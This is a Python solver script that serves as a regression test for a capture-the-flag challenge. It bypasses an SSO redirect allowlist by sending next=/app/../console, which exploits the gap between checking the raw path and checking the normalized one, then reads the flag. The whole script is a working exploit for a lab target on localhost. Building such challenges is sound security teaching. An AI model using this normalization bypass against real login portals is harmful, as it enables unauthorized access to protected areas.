#!/usr/bin/env python3
"""
E4 "Trust the Redirect" — automated solver (regression test).

Intended path, fully automated:
  1. log in through the SSO with a crafted next=/app/../console;
  2. the allowlist checks the RAW first path segment ("app", allowed), but the ticket
     audience and the actual redirect are computed from the NORMALIZED path ("/console"),
     so the portal mints a ticket with aud=console and delivers it to /console;
  3. follow the redirect to /console with that ticket and read the flag.

Standard library only. Usage: python solve.py [base_url]   (default http://localhost:8080)
"""
import re
import secrets
import sys
import urllib.parse
import urllib.request
from http.cookiejar import CookieJar

BASE = (sys.argv[1] if len(sys.argv) > 1 else "http://localhost:8080").rstrip("/")
FLAG_RE = re.compile(r"DataCity\{[0-9A-Za-z_]+\}")


def solve():
    print(f"[*] target: {BASE}")
    jar = CookieJar()
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))

    # Craft next so the raw first segment is "app" (passes the allowlist) but the normalized
    # path is /console (mints an aud=console ticket).
    evil_next = "/app/../console"
    print(f"[*] logging in with next={evil_next}")

    body = urllib.parse.urlencode({
        "login": "solver_" + secrets.token_hex(3),
        "password": "solverpass",
        "next": evil_next,
    }).encode()

    # The opener follows the 302 redirect (to /console?ticket=...) automatically, carrying the
    # ticket in the query string; /console then renders the flag.
    with opener.open(urllib.request.Request(BASE + "/login", data=body), timeout=15) as r:
        final_url = r.geturl()
        html = r.read().decode("utf-8", "replace")

    print(f"[*] landed on: {final_url}")
    if "/console" not in final_url:
        raise SystemExit("[!] redirect did not reach /console — bypass failed")

    m = FLAG_RE.search(html)
    if not m:
        raise SystemExit("[!] reached /console but no flag in the response")
    print(f"[+] FLAG: {m.group(0)}")


if __name__ == "__main__":
    solve()
